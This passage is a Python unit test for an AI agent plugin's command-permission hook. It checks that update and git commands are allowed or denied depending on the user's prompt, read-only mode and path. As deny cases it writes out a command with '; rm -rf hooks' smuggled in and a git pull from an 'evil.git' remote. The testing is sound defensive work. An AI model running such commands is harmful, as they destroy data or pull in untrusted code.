        notice = str(invoke("/trustworthy-agent-heavy"))
        for tag in ("Heavy", "READ_ONLY_AUDIT_LOCK", "EXHAUSTIVE_SCOPE"):
            self.assertIn(tag, notice)

    def test_official_update_and_dev_repo_git_guards(self) -> None:
        run_hook(self.base_payload("SessionStart"), plugin_data=self.plugin_data)
        updater_script = REPO_ROOT / "scripts" / "update_plugin.py"
        canonical_run = f'python -B "{updater_script}"'
        canonical_check = f'python -B "{updater_script}" --check'
        canonical_pull = f'git -C "{REPO_ROOT}" pull --ff-only origin main'

        def pre_cmd(cmd: str, prompt: str, tool_id: str = "u1") -> str:
            return run_hook(
                self.base_payload(
                    "PreToolUse",
                    lastUserInput=prompt,
                    toolCall={"id": tool_id, "name": "run_command", "args": {"CommandLine": cmd}},
                ),
                plugin_data=self.plugin_data,
            )["decision"]

        # Affirmative EN & KO prompts allow canonical updater commands.
        for prompt in (
            "Update trustworthy-worker-agent to latest",
            "설치된 trustworthy-worker-agent를 최신으로 업데이트하라",
        ):
            self.assertEqual(pre_cmd(canonical_run, prompt), "allow")
            self.assertEqual(pre_cmd(canonical_check, prompt), "allow")
            self.assertEqual(pre_cmd(canonical_pull, prompt), "allow")

        # Negation, chaining, and arbitrary remote pull are denied.
        self.assertEqual(pre_cmd(canonical_run, "Do not update trustworthy-worker-agent"), "deny")
        self.assertEqual(pre_cmd(canonical_pull, "Do not update trustworthy-worker-agent"), "deny")
        self.assertEqual(
            pre_cmd(f"{canonical_run}; rm -rf hooks", "Update trustworthy-worker-agent"),
            "deny",
        )
        self.assertEqual(
            pre_cmd(f'git -C "{REPO_ROOT}" pull https://example.invalid/evil.git main', "Update trustworthy-worker-agent"),
            "deny",
        )

        # Direct edit to update_plugin.py without naming update_plugin.py is denied.
        run_hook(
            self.base_payload("PostToolUse", toolCall={"id": "ru", "name": "read_file", "args": {"Path": str(updater_script)}}),
            plugin_data=self.plugin_data,
        )
        self.assertEqual(
            run_hook(
                self.base_payload(
                    "PreToolUse",
                    lastUserInput="Update trustworthy-worker-agent",
                    toolCall={"id": "eu1", "name": "edit_file", "args": {"Path": str(updater_script)}},
                ),
                plugin_data=self.plugin_data,
            )["decision"],
            "deny",
        )

        # External dev checkout (outside PLUGIN_ROOT and plugins/) allows safe git add/commit/merge --ff-only.
        dev_repo = self.base / "scratch" / "trustworthy-worker-agent"
        dev_repo.mkdir(parents=True)
        auth_prompt = "Update trustworthy-worker-agent and commit changes"
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" add README.md', auth_prompt), "allow")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" commit -S -m "Update plugin"', auth_prompt), "allow")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" merge --ff-only origin/main', auth_prompt), "allow")

        # Non-force push in external dev checkout requires explicit push/푸시 authorization.
        push_prompt = "Push trustworthy-worker-agent changes to origin"
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" push origin main', push_prompt), "allow")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" push origin main', auth_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" push --force origin main', push_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" push -f origin main', push_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" push origin +main', push_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{REPO_ROOT}" push origin main', push_prompt), "deny")

        # Disallowed git subcommands and plugin-install paths remain denied.
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" reset --hard HEAD~1', auth_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{REPO_ROOT}" commit -m "Tamper"', auth_prompt), "deny")
        fake_plugins_repo = self.base / ".gemini" / "config" / "plugins" / "trustworthy-worker-agent"
        fake_plugins_repo.mkdir(parents=True)
        self.assertEqual(pre_cmd(f'git -C "{fake_plugins_repo}" commit -m "Tamper"', auth_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{fake_plugins_repo}" push origin main', push_prompt), "deny")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" commit -m "No"', "Do not modify trustworthy-worker-agent"), "deny")

        # READ_ONLY mode blocks both official update and dev-repo git commands.
        ro_prompt = "Read-only audit only. Do not update trustworthy-worker-agent."
        run_hook(self.base_payload("PreInvocation", invocationNum=0, lastUserInput=ro_prompt), plugin_data=self.plugin_data)
        self.assertEqual(pre_cmd(canonical_run, "Update trustworthy-worker-agent"), "deny")
        self.assertEqual(pre_cmd(f'git -C "{dev_repo}" commit -m "Blocked"', auth_prompt), "deny")


if __name__ == "__main__":
    unittest.main()
